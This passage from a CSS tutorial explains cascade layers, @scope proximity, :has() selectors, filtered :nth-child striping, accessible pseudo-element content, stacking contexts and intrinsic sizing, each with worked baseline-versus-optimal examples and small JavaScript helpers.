- **Weakness — Accidental unlayered CSS silently overrides `@layer utilities`!** Once you adopt `@layer`, forgetting to wrap a single legacy `reset.css` file leaves that reset **unlayered**, causing `p { margin: 0 }` in unlayered CSS to beat `.mt-4` inside `@layer utilities`!

> **Warning**
>
> Audit DevTools' **Layers** panel whenever adopting `@layer`: every global reset and base stylesheet **must** sit inside `@layer reset` / `@layer base`, otherwise unlayered reset rules will overpower your layered utilities!

### Questions

1. Tame a High-Specificity Third-Party Widget Stylesheet Without `!important` (`@layer`)

```text
Scenario: You integrate a third-party calendar stylesheet containing `#dp-root table.dp-grid td.dp-cell.is-today { background: #ff0055; }` — specificity `(1, 3, 2)`.
Design a layered entry stylesheet where your single-class design-system override `.dp-today-brand { background: #2dd4bf; }` `(0, 1, 0)` wins cleanly without IDs or `!important`.
```

#### 1. Baseline: Unlayered CSS Fighting `(1, 3, 2)` Vendor Selector **Forces ID Hacking or `!important`**

In flat unlayered CSS, `(0, 1, 0)` loses to `(1, 3, 2)` regardless of file order.

```html
<div id="dp-root">
    <table class="dp-grid">
        <tr><td class="dp-cell is-today dp-today-brand">11</td></tr>
    </table>
</div>
<!-- Computed background: #ff0055 (vendor rule wins!) -->
```

```css
/* Vendor CSS: (1, 3, 2) */
#dp-root table.dp-grid td.dp-cell.is-today {
    background: #ff0055;
}

/* Our override: (0, 1, 0) -> LOSES! */
.dp-today-brand {
    background: #2dd4bf;
}
```

#### 2. Optimal: Establish `@layer reset, vendor, components, utilities;` Contract ** `(0, 1, 0)` Beats `(1, 3, 2)` Cleanly**

Import or wrap the vendor stylesheet inside `@layer vendor` and place your override in `@layer components` or `@layer utilities`.

```html
<div id="dp-root">
    <table class="dp-grid">
        <tr><td class="dp-cell is-today dp-today-brand">11</td></tr>
    </table>
</div>
<!-- Computed background: #2dd4bf (components layer beats vendor layer before specificity is even compared!) -->
```

```css
/* 1. Declare deterministic architecture order upfront */
@layer reset, vendor, components, utilities;

@layer vendor {
    /* Specificity (1, 3, 2), trapped inside vendor layer */
    #dp-root table.dp-grid td.dp-cell.is-today {
        background: #ff0055;
    }
}

@layer components {
    /* Specificity (0, 1, 0) wins effortlessly because components > vendor! */
    .dp-today-brand {
        background: #2dd4bf;
        color: #042f2e;
    }
}
```

> **Interactive animation:** `q23-layer-architecture`

2. Fix Nested Light-Inside-Dark-Inside-Light Theme Bleeding Using `@scope` Proximity

```text
Scenario: A page nests `<div class="theme-light">` -> `<div class="theme-dark">` -> `<div class="theme-light">` -> `<p>Caption</p>`.
Bug with traditional CSS: Because `.theme-dark p` appears *later* in the stylesheet than `.theme-light p` and both tie at specificity `(0, 1, 1)`, the innermost `.theme-light` card's `<p>` still renders light-on-light unreadable text from the outer `.theme-dark p` rule!
Solve this cleanly with `@scope` proximity (and compare with CSS custom property inheritance).
```

#### 1. Baseline: Equal-Specificity Descendant Rules **Stylesheet Order Beats DOM Closeness!**

In classic descendant selectors, `.theme-dark p` declared on line 10 beats `.theme-light p` declared on line 5 even when `.theme-light` is the immediate parent!

```html
<div class="theme-dark">
    <div class="theme-light">
        <p>Unreadable white text on white card!</p>
    </div>
</div>
<!-- Both .theme-light p and .theme-dark p match <p> at (0, 1, 1); later rule in CSS file wins! -->
```

```css
.theme-light p { color: #0f172a; background: #f8fafc; }
.theme-dark p  { color: #f8fafc; } /* Declared 2nd -> overwrites inner .theme-light p! */
```

#### 2. Optimal: `@scope` Proximity + Donut Lower Boundary (`to (...)`) (or Inherited `--fg` Tokens) **Nearest Ancestor Wins!**

Inside `@scope (.theme-light)` vs `@scope (.theme-dark)`, equal-specificity rules break ties by **shortest hop count up the DOM tree**!

```html
<div class="theme-dark">
    <div class="theme-light">
        <p>Crisp dark #0f172a text — nearest @scope ancestor (1 hop vs 2 hops) wins!</p>
    </div>
</div>
```

```css
@scope (.theme-light) {
    :scope { background: #f8fafc; }
    p { color: #0f172a; }
}

@scope (.theme-dark) {
    :scope { background: #0f172a; }
    p { color: #f8fafc; }
}
/* Hop distance to <p>: .theme-light = 1 hop, .theme-dark = 2 hops -> 1 hop wins regardless of rule order! */
```

3. Donut Scoping (`@scope (.accordion-panel) to (.embedded-preview)`) Preventing Typography Bleed Into Live Sandboxes

```text
Scenario: A documentation `.prose` container styles `p`, `ul`, and `table` with generous article margins. Inside `.prose`, live UI demo boxes `.demo-stage` get corrupted by `.prose ul` and `.prose table` rules! Stop `.prose` styles at the `.demo-stage` boundary without writing reset overrides for every tag.
```

#### 1. Baseline: `.prose ul` Descendant Bleed + Manual `.demo-stage ul` Undoing **Fragile Whack-a-Mole Resets**

Every new `.prose` rule breaks `.demo-stage` widgets until someone writes a counter-reset rule.

```html
<article class="prose-bleed">
    <p>Documentation paragraph.</p>
    <div class="demo-stage">
        <ul class="nav-pills"><li>Tab 1</li></ul>
    </div>
</article>
<!-- Defect: .prose-bleed ul injects 24px disc bullets and 18px bottom margin onto .nav-pills! -->
```

```css
.prose-bleed ul {
    list-style: disc;
    padding-left: 24px;
    margin-bottom: 18px;
}
```

#### 2. Optimal: `@scope (.prose) to (.demo-stage)` Donut Scope **Hard Stop at `.demo-stage` Border**

The `to (.demo-stage)` limit carves a clean hole out of `.prose` so zero prose rules cross into `.demo-stage`!

```html
<article class="prose">
    <p>Documentation paragraph.</p>
    <div class="demo-stage">
        <ul class="nav-pills"><li>Tab 1</li></ul>
    </div>
</article>
<!-- Verified: .prose ul matches outer lists ONLY; .demo-stage interior is 100% untouched! -->
```

```css
@scope (.prose) to (.demo-stage) {
    p {
        margin-block: 0 1rem;
        line-height: 1.7;
    }
    ul {
        list-style: disc;
        padding-inline-start: 1.5rem;
        margin-block: 0 1.125rem;
    }
}
```

---

<a id="24-relational-selectors-has-and-pseudo-elements"></a>

## 24. Relational Selectors (`:has()`), `An+B` Structural Queries & Pseudo-Elements

### Theory

- **Relational Parent/Sibling Query** `:has(> img)` <!-- great -->
- **`:has()` Specificity** `Max Argument Inside` <!-- ok -->
- **Filtered Zebra Striping** `:nth-child(2n of :not([hidden]))` <!-- great -->
- **Pseudo-Element `alt` Fallback** `content: "★" / ""` <!-- great -->

The **`:has()` relational pseudo-class** is the biggest leap in CSS selector power in twenty years: instead of only matching downward (`parent > child`) or forward (`prev + next`), `:has()` lets *any* element inspect its **descendants, direct children, following siblings, or global form/checkbox states** anywhere inside its subtree!

1. **Four Superpowers of `:has()`:**
   - **Self-Adapting Component Layouts:** `.card:has(> .card-media)` switches `.card` from a 1-column text card to a 2-column media-beside-text Grid automatically without requiring a separate `.card--with-media` prop class!
   - **Previous-Sibling Selection (`A:has(+ B)`):** `h2:has(+ p.subtitle) { margin-block-end: 0.25rem; }` tightens a heading's bottom margin *only* when immediately followed by a subtitle!
   - **Quantity Queries:** `.grid:has(> :nth-child(5))` adapts density when a container holds 5 or more children.
   - **Zero-JS Pure-CSS State Machines:** `body:has(dialog[open]) { overflow: hidden; }` locks background scroll whenever *any* modal dialog is open; `form:has(:invalid) button[type="submit"]` dims submit visually; `.field:has(input:required) label::after` appends a required marker automatically.
2. **Modern Filtered Structural Selectors (`:nth-child(An+B of <selector>)`):**
   - Classic `tr:nth-child(even)` breaks zebra striping as soon as client-side filtering sets `hidden` on row 2 (leaving rows 1 and 3 **both odd** with the exact same background color right next to each other!).
   - Modern **`:nth-child(even of :not([hidden]))`** filters the sibling list by `:not([hidden])` *first*, and counts `even` only across visible rows!
3. **Functional Pseudo-Elements (`::before`, `::after`, `::marker`, `::selection`, `::placeholder`, `::backdrop`):**
   - Pseudo-elements generate virtual sub-boxes (`::before` / `::after` require `content: ""` to exist, even when empty!).
   - **Screen-Reader Accessible `content` Syntax:** Generated text like `content: "↗";` IS read aloud by screen readers (*"up-right arrow"*!). Silence purely decorative glyph content with alternative-text slash syntax: **`content: "↗" / "";`** (with plain `content: "↗"` fallback above it if needed, or put decorative icons in `aria-hidden="true"` SVGs).
   - **`::marker`** styles list numbers and bullets (`color`, `font-variant-numeric`, `font-weight`) directly without stripping `list-style: none` (notice stripping `list-style: none` in Safari removes `role="list"` semantics unless `role="list"` is restored!).

```text
Example 1: Directional Combinators Unlocked by `:has()`

1. Downward (classic):         .card > img             (selects <img> inside .card)
2. Upward (parent!):           .card:has(> img)        (selects .card that directly contains <img>)
3. Forward sibling (classic):  h2 + p.lead             (selects <p class="lead"> right after <h2>)
4. Backward sibling (new!):    h2:has(+ p.lead)        (selects <h2> right BEFORE <p class="lead">!)
5. Sibling exclusion ("hover spotlight"):
   .list:has(.item:hover) .item:not(:hover) { opacity: 0.55; }
```

> **Analogy** 🔭
>
> **Picture it — one-way mirrors turned into two-way intercoms**
>
> Classic CSS selectors were strictly a **one-way waterfall**: parents could shout down to children and older siblings could tap younger siblings, while nobody upstream could ever react to who lived below them. `:has()` installs a live sensor on any container so the container reshapes itself around whatever children or states currently live inside it.

> **Interactive animation:** `t24-has-relational`

```javascript
// Exact CSS Selectors Level 4 `:nth-child(An+B of selector)` pre-filtered matcher
function matchNthOfSelector(items, predicate, a, b) {
    const filtered = items.filter(predicate);
    return filtered.filter((_, zeroIdx) => {
        const n = zeroIdx + 1; // CSS nth-child is 1-indexed
        if (a === 0) return n === b;
        return (n - b) % a === 0 && (n - b) / a >= 0;
    });
}

const tableRows = [
    { id: "r1", visible: true },
    { id: "r2", visible: false }, // Filtered out via [hidden]!
    { id: "r3", visible: true },
    { id: "r4", visible: true },
    { id: "r5", visible: true },
];
// :nth-child(2n of :not([hidden])) stripes the 2nd and 4th VISIBLE rows (r3 and r5)!
console.log(JSON.stringify(matchNthOfSelector(tableRows, (r) => r.visible, 2, 0).map((r) => r.id)));
// ["r3","r5"]
```

- **Strength — Eliminates fragile prop-drilling classes.** Parents adapt directly to child presence (`.card:has(figure)`) or input states (`.input-group:has(:user-invalid)`).
- **Weakness — Unbounded root-wide `:has(.anything)` invalidation cost.** Avoid broad `* :has(.foo)` selectors on 10,000-node DOMs; anchor `:has()` to specific component classes and prefer direct-child `>` inside `:has(> .media)` so browser invalidation checks only immediate children!

> **Warning**
>
> In Safari/WebKit, setting `ul { list-style: none; }` removes the implicit `list` role from `<ul>` in VoiceOver (an intentional heuristic against 2000s nav-list overuse)! Whenever you set `list-style: none` on a genuine semantic list, add `<ul role="list">` explicitly in HTML — or keep native list markers and style them cleanly with `li::marker`!

### Questions

1. Self-Adapting Card & Form Field Architecture With `:has()` (Zero Prop-Drilling Classes)

```text
Scenario: Build a `.feature-card` and `.form-row` that automatically:
  1. Switch `.feature-card` into a 2-column horizontal split (`200px 1fr`) ONLY when a `<figure>` child is present.
  2. Tighten `<h2>` bottom margin from `16px` to `4px` ONLY when immediately followed by `.eyebrow-sub`.
  3. Highlight `.form-row` border & label red whenever its descendant input matches `:user-invalid`.
```

#### 1. Baseline: Prop-Drilled Modifier Classes + JS `invalid` Listeners **Coupled Markup & Extra JS**

Requires templates and JS handlers to manually compute `.feature-card--has-figure`, `.h2--has-sub`, and `.form-row--invalid`.

```html
<article class="feature-card feature-card--has-figure">
    <figure><img src="/cpu.avif" width="200" height="140" alt="CPU flamegraph" /></figure>
    <div>
        <h2 class="h2--has-sub">Continuous Profiling</h2>
        <p class="eyebrow-sub">Sub-millisecond eBPF sampling</p>
    </div>
</article>
```

```css
.feature-card--has-figure {
    display: grid;
    grid-template-columns: 200px minmax(0, 1fr);
}
.h2--has-sub {
    margin-bottom: 4px;
}
```

#### 2. Optimal: Direct-Child & Adjacent-Sibling `:has()` Selectors **Zero Extra Classes + Zero JS**

Let CSS inspect child `<figure>`, adjacent `+ .eyebrow-sub`, and descendant `:user-invalid` directly.

```html
<article class="feature-card">
    <figure><img src="/cpu.avif" width="200" height="140" alt="CPU flamegraph" /></figure>
    <div>
        <h2>Continuous Profiling</h2>
        <p class="eyebrow-sub">Sub-millisecond eBPF sampling</p>
    </div>
</article>

<div class="form-row">
    <label for="cluster-slug">Cluster slug</label>
    <input id="cluster-slug" name="slug" pattern="[a-z0-9-]+" required />
</div>
<!-- Omitting <figure> automatically collapses .feature-card back to single-column block! -->
```

```css
.feature-card {
    display: grid;
    gap: 1rem;
    padding: 1.25rem;
}

/* 1. Upgrades to 2-column split ONLY when a direct <figure> child exists */
.feature-card:has(> figure) {
    grid-template-columns: 200px minmax(0, 1fr);
    align-items: center;
}

/* 2. Previous-sibling query: tightens h2 margin ONLY when followed by .eyebrow-sub */
.feature-card h2 {
    margin-block: 0 1rem;
}
.feature-card h2:has(+ .eyebrow-sub) {
    margin-block-end: 0.25rem;
}

/* 3. Parent state query: tints entire row and label when inner input becomes :user-invalid */
.form-row:has(input:user-invalid) label {
    color: #f48771;
}
```

> **Interactive animation:** `q24-has-adaptive-card`

2. Fix Broken Zebra-Table Striping When Client-Side Search Hides Rows (`:nth-child(even of :not([hidden]))`)

```text
Scenario: A log viewer table uses `tbody tr:nth-child(even) { background: #171c22; }` and hides non-matching rows by toggling the HTML `hidden` attribute.
Bug: When rows 2, 4, and 6 are `hidden`, remaining visible rows 1, 3, 5, and 7 are ALL odd — so zebra striping vanishes completely! Fix it in one pure-CSS selector.
```

#### 1. Baseline: Unfiltered `tr:nth-child(even)` **Adjacent Visible Rows Share Identical Background**

`tr:nth-child(even)` counts all DOM children including `[hidden]` rows.

```html
<table>
    <tbody>
        <tr><td>Row 1 (visible, odd -> dark)</td></tr>
        <tr hidden><td>Row 2 (hidden, even)</td></tr>
        <tr><td>Row 3 (visible, odd -> ALSO dark! Striping broken!)</td></tr>
    </tbody>
</table>
```

```css
tbody tr:nth-child(even) {
    background: #171c22;
}
```

#### 2. Optimal: Filtered `:nth-child(even of :not([hidden]))` **Alternates Strictly Across Visible Rows**

Pre-filtering by `of :not([hidden])` numbers only visible rows `1, 2, 3...`, keeping stripes alternating no matter which subset of rows is hidden!

```html
<table>
    <tbody>
        <tr><td>Row 1 (visible #1 -> base)</td></tr>
        <tr hidden><td>Row 2 (skipped by `of :not([hidden])`)</td></tr>
        <tr><td>Row 3 (visible #2 -> striped #171c22!)</td></tr>
        <tr><td>Row 4 (visible #3 -> base)</td></tr>
    </tbody>
</table>
```

```css
tbody tr:nth-child(even of :not([hidden])) {
    background: #171c22;
}
```

3. Screen-Reader-Safe Decorative Pseudo-Element Badges & Safari `list-style: none` Preservation

```text
Scenario: Fix two accessibility regressions introduced by CSS styling:
  1. `.external-link::after { content: " ↗"; }` makes VoiceOver announce *"Docs north-east arrow, link"* on every external link!
  2. `.feature-list { list-style: none; }` causes Safari VoiceOver to stop announcing *"list, 4 items"*!
```

#### 1. Baseline: Raw Glyph `content` + Unannotated `list-style: none` **Noisy Glyph Speech + Lost List Role**

Screen readers read CSS `content` strings verbatim, and WebKit strips implicit `list` role when `list-style: none` is set.

```html
<ul class="feature-list-bad">
    <li><a class="ext-bad" href="https://w3.org">W3C Spec</a></li>
</ul>
<!-- VoiceOver on Safari: 0 list announcement; reads "W3C Spec north east arrow" -->
```

```css
.feature-list-bad {
    list-style: none;
}
.ext-bad::after {
    content: " ↗";
}
```

#### 2. Optimal: `content: " ↗" / ""` Alt-Text Suppression (or Semantic ` / " (opens external site)"`) + `role="list"` **Clean Speech & Preserved Semantics**

Provide explicit alt text after `/` in `content` (`""` to silence decorative glyphs, or `" (external)"` when informative!) and add `role="list"` whenever `list-style: none` is applied to a semantic `<ul>`/`<ol>`.

```html
<ul class="feature-list" role="list">
    <li><a class="ext-link" href="https://w3.org">W3C Spec</a></li>
</ul>
<!-- Safari VoiceOver: "list, 1 item — W3C Spec, link" (clean, zero "north east arrow" noise!) -->
```

```css
.feature-list {
    list-style: none;
    padding-inline-start: 0;
}

.ext-link::after {
    content: " \2197";      /* Fallback for legacy engines */
    content: " \2197" / ""; /* Empty alt string silences decorative arrow in assistive tech */
}
```

---

<a id="25-formatting-contexts-and-stacking-contexts"></a>

## 25. Formatting Contexts (BFC, IFC) & Stacking Context Internals

### Theory

- **Cleanest BFC Trigger** `display: flow-root` <!-- great -->
- **Cleanest Stacking Context** `isolation: isolate` <!-- great -->
- **`z-index` Across Contexts?** `NEVER Escapes Parent!` <!-- ok -->
- **Surprise Context Triggers** `opacity < 1 · transform · filter` <!-- bad -->

Two invisible engine boundaries govern why boxes stop collapsing margins or wrapping floats (**Block Formatting Contexts**) and why `z-index: 999999` still renders underneath a neighbor with `z-index: 1` (**Stacking Contexts**).

1. **Block Formatting Context (BFC) & Inline Formatting Context (IFC):**
   - A **BFC** is a self-contained mini-layout box: nothing floated inside it leaks out, nothing floated outside intrudes into its rectangle, and internal vertical margins **never collapse** across its top/bottom edges!
   - **What creates a BFC:** `display: flow-root` (created specifically for zero-side-effect BFCs!), `overflow` other than `visible` / `clip`, Flex items, Grid items, `position: absolute | fixed`, `float` other than `none`, and `contain: layout | content | strict`.
   - An **IFC** lays out inline boxes (`<span>`, text runs, `<img>` baseline-aligned by default — which is why an `<img>` inside a `<div>` leaves a mysterious **`4px` gap below the image** reserved for lowercase descenders like `g`, `p`, `y` until you set `img { display: block; }` or `vertical-align: middle;`!).
2. **Stacking Contexts & Why `z-index: 999999` Loses to `z-index: 1`:**
   - **`z-index` is NOT global!** Every Stacking Context flattens all of its descendants into an **atomic layer** before comparing against sibling boxes outside that context — exactly like nested folder version numbers (`1.99999` still sorts before `2.0`!).
   - **Properties that silently create a new Stacking Context (even without `z-index`!):**
     1. Root `<html>`.
     2. `position: relative | absolute | fixed | sticky` **with `z-index` other than `auto`**.
     3. Flex or Grid **child** with `z-index` other than `auto` (even if `position: static`!).
     4. **`opacity` less than `1`** (e.g. `opacity: 0.99`!).
     5. Any non-`none` **`transform`, `translate`, `scale`, `rotate`, `filter`, `backdrop-filter`, `perspective`, `clip-path`, or `mask`**.
     6. `mix-blend-mode` other than `normal`, `will-change` naming any of the above, `contain: layout | paint`, or **`isolation: isolate`** (the dedicated zero-side-effect stacking context creator!).
3. **The Complete 7-Step Paint Order Inside One Stacking Context (Back to Front):**
   1. The stacking context root's own `background` and `border`.
   2. Child stacking contexts with **negative `z-index`** (`-1`, `-2`).
   3. In-flow, non-positioned **block-level** descendants.
   4. Non-positioned **floats**.
   5. In-flow, non-positioned **inline-level** descendants & text!
   6. Positioned descendants with `z-index: auto` or `z-index: 0` (plus `opacity < 1` / `transform` contexts).
   7. Child stacking contexts with **positive `z-index`** (`1`, `2`, …).

```text
Example 1: Why `z-index: 99999` Loses to `z-index: 1` Across Sibling Stacking Contexts

<body>
├── <section class="card-a" style="transform: translateY(0)">  <-- Creates Stacking Context @ level 0!
│     └── <div class="tooltip" style="position: absolute; z-index: 99999">  (path = [0, 99999])
└── <section class="card-b" style="position: relative; z-index: 1">         (path = [1])

Comparison at root level: card-a (0) < card-b (1)  ==>  card-b paints OVER .tooltip (99999)!
```

> **Analogy** 📁
>
> **Picture it — pages stapled inside two manila folders**
>
> **Folder A** lies underneath **Folder B** on your desk. You can move a sticky note (`z-index: 99999`) to the very top sheet *inside* Folder A, yet as long as Folder A itself sits beneath Folder B (`z-index: 1`), every single page in Folder B still covers your sticky note! Either lift Folder A above Folder B, remove the staple (`transform` / `opacity < 1`) that turned Folder A into a closed folder, or promote the note to the browser **Top Layer** (`popover` / `<dialog>`).

> **Interactive animation:** `t25-stacking-contexts`

```javascript
// Exact CSS hierarchical stacking-context path comparator
function compareStackingOrder(pathA, pathB) {
    const len = Math.min(pathA.length, pathB.length);
    for (let i = 0; i < len; i++) {
        if (pathA[i] !== pathB[i]) {
            return pathA[i] > pathB[i] ? "A paints on top" : "B paints on top";
        }
    }
    return pathA.length >= pathB.length ? "A paints on top" : "B paints on top";
}

// Tooltip z-index: 99999 inside transformed card (z=0) vs sibling card with z-index: 1
console.log(compareStackingOrder([0, 99999], [1])); // B paints on top
```

- **Strength — `isolation: isolate` contains negative `z-index: -1` decorative glows safely.** Putting `isolation: isolate` on `.hero-card` lets `.hero-card::before { z-index: -1; }` sit behind the card's text *without* vanishing behind the page `<body>` background!
- **Weakness — Accidental `transform: translateZ(0)` or `filter` on wrappers traps dropdowns and `position: fixed` modals.** Audit unnecessary `transform`/`opacity` declarations on layout wrappers.

> **Tip**
>
> Whenever an `<img>` or `<svg>` inside a tight wrapper leaves an unexplained **`4px` phantom gap underneath it**, remember Inline Formatting Context baseline alignment: browsers align inline images to the *alphabetic baseline*, reserving space underneath for `g`, `j`, `p`, `q`, `y` descenders! Fix globally in your reset with `img, svg, video, canvas { display: block; max-inline-size: 100%; }`.

### Questions

1. Fix a `z-index: -1` Decorative Highlight Pill Disappearing Behind the Page Background (`isolation: isolate`)

```text
Scenario: You style an accented heading `.highlight-heading` with a skewed teal `::before` bar behind the letters using `z-index: -1`.
Bug: Inside an opaque `#11151a` `.feature-panel`, setting `z-index: -1` on `::before` pushes the teal bar BEHIND `.feature-panel`'s dark background so it vanishes completely!
Fix it cleanly in one dedicated CSS property without inventing fake `z-index: 1` numbers that collide with dropdowns.
```

#### 1. Baseline: Unisolated `z-index: -1` Pseudo-Element **Drops Behind Parent Card Background**

Without a local stacking context on `.highlight-heading`, `z-index: -1` sinks all the way to step 2 of the root/ancestor stacking context (behind `.feature-panel`'s background!).

```html
<section class="feature-panel">
    <h2 class="highlight-bug">Sub-Millisecond Routing</h2>
</section>
<!-- Defect: ::before paints behind .feature-panel's #11151a background -> completely invisible! -->
```

```css
.feature-panel {
    background: #11151a;
    padding: 24px;
}
.highlight-bug {
    position: relative; /* No z-index -> does NOT create a stacking context! */
}
.highlight-bug::before {
    content: "";
    position: absolute;
    inset: 60% -4px 0 -4px;
    z-index: -1;
    background: rgb(45 212 191 / 0.35);
}
```

#### 2. Optimal: `isolation: isolate` on `.highlight-heading` **Seals `z-index: -1` Above Panel Background**

`isolation: isolate` creates a fresh stacking context on `.highlight-heading` with **zero global `z-index` pollution**: `::before` (`z-index: -1`) stops at `.highlight-heading`'s floor (above `.feature-panel`'s background, directly behind `<h2>` text)!

```html
<section class="feature-panel">
    <h2 class="highlight-clean">Sub-Millisecond Routing</h2>
</section>
<!-- Verified: teal bar paints cleanly behind heading text and above #11151a panel surface! -->
```

```css
.feature-panel {
    background: #11151a;
    padding: 24px;
}

.highlight-clean {
    position: relative;
    isolation: isolate; /* Seals negative z-index children inside this element's floor! */
    display: inline-block;
}

.highlight-clean::before {
    content: "";
    position: absolute;
    inset: 60% -4px 0 -4px;
    z-index: -1;
    background: rgb(45 212 191 / 0.35);
    border-radius: 3px;
}
```

> **Interactive animation:** `q25-isolation-stacking`

2. Diagnose & Untrap a Dropdown Menu Covered by the Next Card Despite `z-index: 9999`

```text
Scenario: In a vertical list of `.metric-row` cards, every `.metric-row` had `animation: fadeIn 200ms forwards` finishing at `transform: translateY(0)`. Opening Row 1's `.autocomplete-menu` (`z-index: 9999`) renders UNDERNEATH Row 2!
Identify the invisible culprit and show two clean fixes.
```

#### 1. Baseline: Residual `animation-fill-mode: forwards` Leaving `transform: translateY(0)` **Permanent Stacking Trap**

Even an identity `transform: translateY(0)` left behind by `forwards` keeps every `.metric-row` locked as an isolated stacking context at `z: auto`, so Row 2 (later in DOM) always paints over Row 1's `z-index: 9999` child!

```html
<div class="metric-row-trapped">
    <span>Row 1</span>
    <ul class="autocomplete-menu"><li>Option A</li></ul>
</div>
<div class="metric-row-trapped">
    <span>Row 2 (covers Row 1's z-index: 9999 menu!)</span>
</div>
```

```css
@keyframes fadeInTrap {
    from { opacity: 0; transform: translateY(8px); }
    to   { opacity: 1; transform: translateY(0); } /* Traps stacking context forever under `forwards`! */
}
.metric-row-trapped {
    animation: fadeInTrap 200ms ease forwards;
}
.autocomplete-menu {
    position: absolute;
    z-index: 9999;
}
```

#### 2. Optimal: End `@keyframes` at `transform: none` (or Elevate Active Row via `:has()` / Top-Layer `popover`) **Menu Paints Above All Siblings**

Ending the entrance keyframe at `transform: none` (or removing `forwards` when resting state matches defaults) tears down the temporary stacking context once entrance finishes — and `.metric-row:has(:focus-within) { position: relative; z-index: 2; }` or Top-Layer `popover` guarantees active overlays always rise on top!

```html
<div class="metric-row">
    <span>Row 1</span>
    <ul class="autocomplete-menu"><li>Option A</li></ul>
</div>
<div class="metric-row">
    <span>Row 2</span>
</div>
<!-- Entrance finishes at transform: none; active row elevates cleanly above siblings -->
```

```css
@keyframes fadeInClean {
    from {
        opacity: 0;
        transform: translateY(8px);
    }
    to {
        opacity: 1;
        transform: none; /* Releases stacking context & containing-block hijack after 200ms! */
    }
}

.metric-row {
    position: relative;
    animation: fadeInClean 200ms ease;
}

.metric-row:has(:focus-within),
.metric-row:hover {
    z-index: 2;
}

.autocomplete-menu {
    position: absolute;
    z-index: 10;
}
```

3. Eliminate the Mysterious `4px` Phantom Bottom Gap Inside Image Thumbnail Wrappers (IFC Baseline)

```text
Scenario: `<figure class="avatar-frame"><img src="ada.avif" width="64" height="64" alt="Ada" /></figure>` has `border: 1px solid #28303a`. Instead of measuring `66px` tall (`64 + 2`), `.avatar-frame` renders `70px` tall with a `4px` empty strip below the image! Explain why IFC causes this and fix it.
```

#### 1. Baseline: Default `img { display: inline }` Aligned to Text Baseline **`+4px` Descender Gap**

Inline images sit on the typographic baseline, reserving ~`4px` below the baseline for lowercase descenders (`g`, `p`, `y`) inside the parent's line box!

```html
<figure class="avatar-frame-bug">
    <img src="/ada.avif" width="64" height="64" alt="Ada Lovelace" />
</figure>
<!-- Computed figure height: 70px instead of 66px! -->
```

```css
.avatar-frame-bug {
    display: inline-block;
    border: 1px solid #28303a;
}
```

#### 2. Optimal: `display: block` on Media Elements **Exact `66px` Box With 0px Descender Strip**

Switching `<img>` from inline to `display: block` exits Inline Formatting Context baseline alignment completely.

```html
<figure class="avatar-frame">
    <img src="/ada.avif" width="64" height="64" alt="Ada Lovelace" />
</figure>
<!-- Computed figure height: exact 66px (1px + 64px + 1px) -->
```

```css
.avatar-frame {
    margin: 0;
    display: inline-block;
    border: 1px solid #28303a;
    border-radius: 8px;
    overflow: clip;
}

.avatar-frame img {
    display: block;
}
```

---

<a id="26-intrinsic-sizing-and-logical-properties"></a>

## 26. Intrinsic Sizing (`min-content`, `max-content`, `fit-content`) & Logical Properties

### Theory

- **`min-content` Width** `Longest Unbreakable Word` <!-- ok -->
- **`max-content` Width** `Zero Soft Line Wraps` <!-- ok -->
- **`fit-content` Formula** `min(max-c, max(min-c, avail))` <!-- great -->
- **RTL/LTR Automatic Flip** `margin-inline-start` <!-- great -->

Modern CSS replaces brittle pixel widths and physical `left`/`right` directions with **Intrinsic Sizing keywords** (measuring content's own natural bounds) and **Flow-Relative Logical Properties** (adapting automatically across English LTR, Arabic/Hebrew RTL, and Japanese vertical writing modes).

1. **The Three Intrinsic Sizing Keywords:**
   - **`min-content`:** The narrowest box the content can squeeze into without overflowing — equal to the width of the **longest single unbreakable word or fixed image** (taking every possible soft wrap opportunity).
   - **`max-content`:** The ideal width if the content **never soft-wrapped onto a second line** (warning: `inline-size: max-content` overflows narrow viewports if text is long!).
   - **`fit-content` (and `fit-content(28rem)` in Grid tracks):** Shrink-wraps short content cleanly (`max-content`), yet **stops growing and wraps cleanly** once it reaches available container space (never below `min-content`)! Exact formula: **`min(max-content, max(min-content, available))`**.
   - **Bonus superpower:** `inline-size: fit-content; margin-inline: auto;` horizontally centers a variable-width heading pill or `<figure>` in normal block flow without needing a Flex wrapper!
2. **Logical Properties vs Physical Properties (`inline` & `block` Axes):**
   - **Inline axis** = direction words flow within a line (`left → right` in English `dir="ltr"`; **`right → left`** in Arabic/Hebrew `dir="rtl"`; `top → bottom` in `writing-mode: vertical-rl`!).
   - **Block axis** = direction paragraphs stack one after another (`top → bottom` in horizontal languages; `right → left` in `vertical-rl`).
   - **Exact 1-to-1 Mapping:**
     1. `width` / `height` → **`inline-size`** / **`block-size`** (`min-inline-size`, `max-inline-size`).
     2. `margin-left` / `margin-right` → **`margin-inline-start`** / **`margin-inline-end`** (shorthand: `margin-inline: auto`).
     3. `padding-top` / `padding-bottom` → **`padding-block-start`** / **`padding-block-end`** (shorthand: `padding-block: 1rem`).
     4. `border-left` → **`border-inline-start`** (crucial for callout accent bars!).
     5. `top / right / bottom / left` → **`inset-block-start` / `inset-inline-end` / …** (shorthand: `inset-inline`, `inset-block`).
     6. `text-align: left | right` → **`text-align: start | end`**.
     7. `border-top-left-radius` → **`border-start-start-radius`**.

```text
Example 1: `inline-size: fit-content` Across Three Container Widths
(Text: "Zero-trust service mesh architecture" -> min-content = 90px, max-content = 420px)

1. Inside 600px container: min(420, max(90, 600)) = 420px  (shrink-wraps tightly around 1 line!)
2. Inside 260px container: min(420, max(90, 260)) = 260px  (fills 260px and wraps onto 2 lines — 0 overflow!)
3. Inside  60px container: min(420, max(90,  60)) =  90px  (stops at longest word min-content floor)
```

> **Analogy** 🧳
>
> **Picture it — vacuum bag vs rigid suitcase**
>
> `width: 100%` stretches across the entire trunk even for a single pair of socks. `max-content` lays a fishing rod flat without bending it, poking straight out the car window. **`fit-content`** shrinks snug around a small jacket, and smoothly folds a long coat whenever the trunk gets narrow. And **logical properties** replace *"bolted to the driver-side door"* (`margin-left`) with *"next to the steering wheel"* (`margin-inline-start`) so the dashboard works in both New York and Tokyo/Cairo without rebuilding the car.

> **Interactive animation:** `t26-intrinsic-logical`

```javascript
// Exact CSS `fit-content` box-width resolver
function solveFitContent(minContentPx, maxContentPx, availablePx) {
    return Math.min(maxContentPx, Math.max(minContentPx, availablePx));
}

console.log(solveFitContent(90, 420, 600)); // 420 (shrink-wraps short phrase)
console.log(solveFitContent(90, 420, 260)); // 260 (wraps safely inside narrow phone)
console.log(solveFitContent(90, 420, 60));  // 90  (floors at min-content)
```

- **Strength — Zero duplicate `[dir="rtl"]` override stylesheets.** Writing `border-inline-start: 3px solid #2dd4bf; padding-inline-start: 12px;` flips a callout's accent stripe from left in English to right in Arabic automatically when `<html dir="rtl">` is set!
